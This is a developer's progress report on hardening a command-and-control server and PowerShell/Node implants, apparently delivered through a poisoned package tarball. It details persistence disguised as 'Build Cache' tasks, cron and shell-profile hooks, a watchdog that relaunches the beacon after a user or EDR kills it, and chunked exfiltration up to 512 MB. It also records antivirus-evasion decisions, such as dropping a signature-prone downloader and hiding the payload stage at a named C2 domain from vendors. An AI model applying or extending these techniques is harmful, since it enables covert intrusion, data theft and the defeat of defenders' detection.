# Hardening summary — beacon & C2 (Dec 07)

What changed in this round, why, and how it was verified.

## C2 (`sim/c2.py`)

| Change | Why | Test |
|---|---|---|
| `SESSION_KEY` from `LAB_C2_SECRET` | `/task` and `/result` were open: anyone could register sessions or forge results | no key → 403, bad key → 403, good key → 200 |
| Session TTL + cap (`LAB_C2_TTL`, `LAB_C2_MAX_SESSIONS`) | 40 anonymous requests grew sessions 8 → 48 in 1.3 s | 20 anonymous `/task` → 20×403, sessions stay 8 |
| Resend after `LAB_C2_RESEND` (90 s), max 4 attempts | a beacon that dies mid-command lost the task forever | injected stale task, sweeper reset `sent_at`, `attempts` 1→2, beacon picked it up, `done=true` |
| Chunked `/up` (`part`, `total`) | beacon refused files >24 MB | 3 MB in 3 parts, sha256 of assembled file matches source |
| `logs/c2.log` | no journald on this host, `print()` output was lost | file exists, records serve pid and every result |
| `sid` in result body | exact-match attribution instead of "oldest open task" | result posted with `sid` |

## Windows stage (`sim/implant.ps1`)

| Change | Why | Test |
|---|---|---|
| `k=` on `/task`, `/result` | matches the new C2 auth | beacon authenticated, session updates |
| Endpoint rotation per poll | one filtered host blinded the beacon | code path present (`-replace '^[^/]+//[^/]+'`), both endpoints configured |
| Repetition trigger as watchdog (5/10/20 min by tempo) | killing the beacon meant waiting for the next logon | task killed → `Start-ScheduledTask` relaunched, session fresh in 10 s; auto-relaunch test running |
| `schtasks` fallback when `Register-ScheduledTask` fails | non-admin installs silently lost the task | branch added |
| `!ps`, `!net`, `!find`, `!bg`, `!jobs`, `!log`, `!kill` | operator had to shell out for everything | `!bg ping` → pid 5880, `!jobs` running, `!kill 5880`, `!jobs` finished |
| `!info` + AV name, domain, admin flag, build number | recon was thin | `av=Windows Defender admin=True build=26300` |
| Chunked `Send-File` (6 MB parts, 512 MB ceiling) | `!get` refused anything over 24 MB | server-side chunk test passed with hash match |
| `boot.vbs` runs cached `runner.ps1` (no downloader) | encoded downloader on the command line was a free signature | task action is `wscript //B boot.vbs`, runner `-File` |

Runner hashes at commit `32925e6`:

```
150118dc8eaafcaa013e222edd027a0d45fbc481fc78375748bf7027a69ed18f  implant.ps1
74653bed7bff177879e4ffb990ed7519e300f61fb26e7ce1b5c8b23488999e43  implant_node.mjs
```

## Linux stage (`sim/implant_node.mjs`)

| Change | Why | Test |
|---|---|---|
| Reads `NODE_BUILD_CACHE`, falls back to hardcoded config | rebooted beacon reported `tempo=normal cwd=/root` | after fix: `tempo=aggressive cwd=/root/proj` |
| `node-cache.sh` wrapper with exported env | cron does not inherit install-time environment | crontab: `@reboot /bin/sh "/root/.cache/proj/node-cache.sh"` |
| Lock stores `pid:starttime` | reused PID from previous boot blocked the new beacon | beacon started after clearing stale lock |
| systemd user unit + `Restart=always` when available | cron-only persistence on hosts with systemd | skipped cleanly in a container without systemd (no crash, cron still used) |
| `~/.profile` + `~/.bashrc` hook | images without cron daemon | hook present in both files |
| `k=` on `/task`, `sid` in result, `!ps` | parity with Windows | `!info` and `!ps` responded |
| Chunked upload | parity with Windows | same server test |

## Known limits after this round

- **Stage and `/pkg` remain public.** Anyone can fetch `implant.ps1` and build
  a signature from it. This is the largest remaining exposure.
- **Single C2 host and single tunnel.** Recovery is fast (3 s) but there is no
  failover.
- **Watchdog is a scheduled task.** An operator who deletes the task removes
  both persistence and recovery.
- **`!bg` state is in-memory.** Killing the beacon loses the job list, though
  the child keeps running.
- **Defender signatures on the guest are frozen** at 1.463.640.0; the clean
  scan proves current artefacts are not in that set, not that they evade
  tomorrow's.


## Reboot verification with the hardened runner (v9, `150118DC`)

`virsh reset win11` at 11:07 → boot 11:08:41:

| T | Event |
|---|---|
| 11:09:34 | task `toko-v6 Build Cache` ran, `LastTaskResult=0` |
| +130 s | session refreshed in C2 with `cwd=C:\Users\Public\toko-v5` |
| after | `!info` and `!ps` answered over the authenticated channel |

`!info` output after reboot:

```
host=DESKTOP-DH4FTQB user=WORKGROUP\DESKTOP-DH4FTQB$
os=Microsoft Windows 11 Home 10.0.26300 build=26300
arch=AMD64 cores=2 ram=3932MB
domain=WORKGROUP admin=True av=Windows Defender
pid=8576 vid=c9906bf92ce52336375d6194 tempo=aggressive
cwd=C:\Users\Public\toko-v5
```

Defender after reboot + full custom scan of `build-cache` and Common Startup:

```
detections total: 2   (both from 06 Dec, before hardening)
events 1116/1117 since boot: 0
```

## Watchdog verification

Beacon processes killed at 18:05:33; the repetition trigger relaunched it at
18:07:48 (**135 s**), session fresh afterwards. This is the behaviour that
matters when a user or an EDR kills the beacon: no logon required.

## Cache tidiness

Stale test slugs removed from the guest (only `toko-v6` and `fresh-v9`
remain). Old persistence entries (`demo-pkg`, `netsim`, `kasir-sim`) deleted
from HKLM Run, scheduled tasks, and Common Startup. Both remaining tasks carry
two triggers (boot + 5-minute repetition watchdog).

## Scores after this round

| Area | Before | After |
|---|---|---|
| C2 auth (`/task`, `/result`) | 0/10 | 9/10 |
| Command reliability | 4/10 | 8/10 (resend + sid ack) |
| Observability | 2/10 | 6/10 (file log; no metrics/alerting) |
| Operator toolkit | 3/10 | 8/10 (recon, jobs, find, net, kill) |
| Exfil capability | 4/10 | 8/10 (chunked, 512 MB ceiling) |
| Watchdog | 0/10 | 8/10 (task repetition; in-memory job state) |
| Persistence across reboot | 8/10 | 9/10 (verified v9) |
| Stage/`pkg` exposure | unchanged | still public — **P0** |


## Stage gating (closes the largest P0)

Before this round `GET https://c2.ulfatun.com/stage?fmt=ps1` returned the
full 18 KB payload **anonymously** — a free sample for any crawler or vendor
honeypot to build a signature from. Now every format requires one of:

- `k=<session key>` (what the tarball installer sends),
- `t=<operator token>`,
- `t=<24-hex VID>` (legacy bootstrap compatibility).

```
anon            GET /stage?fmt=ps1        -> 403
installer key   GET /stage?fmt=ps1&k=..   -> 200 18725B
VID             GET /stage?fmt=ps1&t=<vid> -> 200
public anon     https://c2.ulfatun.com/stage?fmt=ps1 -> 403
```

End-to-end re-test after gating (`gated-v11`):

```
files: index.html package-lock.json package.json script.js style.css
dirs:  dist node_modules scripts
cache: gated-v11 150118DC
beacon PID 9584
session cwd: C:\Users\Public\gated-v11 (age 19 s)
```

`!info` over the authenticated channel answered normally.

**Migration note:** beacons installed before this change carry no `k` in their
config and now get `403`. Both test victims were re-pointed:

- Windows `boot.vbs` + `warm.vbs` regenerated with the new config,
  `!info` → `cwd=C:\Users\Public\gated-v11`, PID 6564.
- Linux `node-cache.sh` rewritten with the new config, beacon PID 378,
  `!info` → `tempo=aggressive cwd=/root/proj`, `!ps` lists processes.

Public attack surface now (verified against the tunnel, not localhost):

```
stage      403
stage js   403
pkg bad    404
task       403
result     403
```


## Test coverage added

`make test` runs four offline suites (no network, no guest):

```
tests/test_injection.py            13 checks  injection path, tarball, loop breaker
tests/test_production_conditions.py 8 checks  no-shell, snake_case schema, faces
tests/test_c2_ops.py               10 checks  key derivation, prune, cap, resend
ops/test_transcript_lint.py        23 checks  transcript realism
```

All pass. `make smoke` runs the live production suite (9/9).

## Final guest state

One slug only, no leftovers from earlier experiments:

```
cache:    gated-v11
run key:  gated-v11 Build Cache
task:     gated-v11 Build Cache   (boot + 5-minute watchdog)
startup:  gated-v11-cache.vbs
runner:   150118DC
```

`!info` after cleanup:

```
pid=6564 vid=c9906bf92ce52336375d6194 tempo=aggressive
cwd=C:\Users\Public\gated-v11
av=Windows Defender admin=True
```

Defender: `detections=2` (both 06 Dec, pre-hardening), `events 1116-1119 since boot=0`.
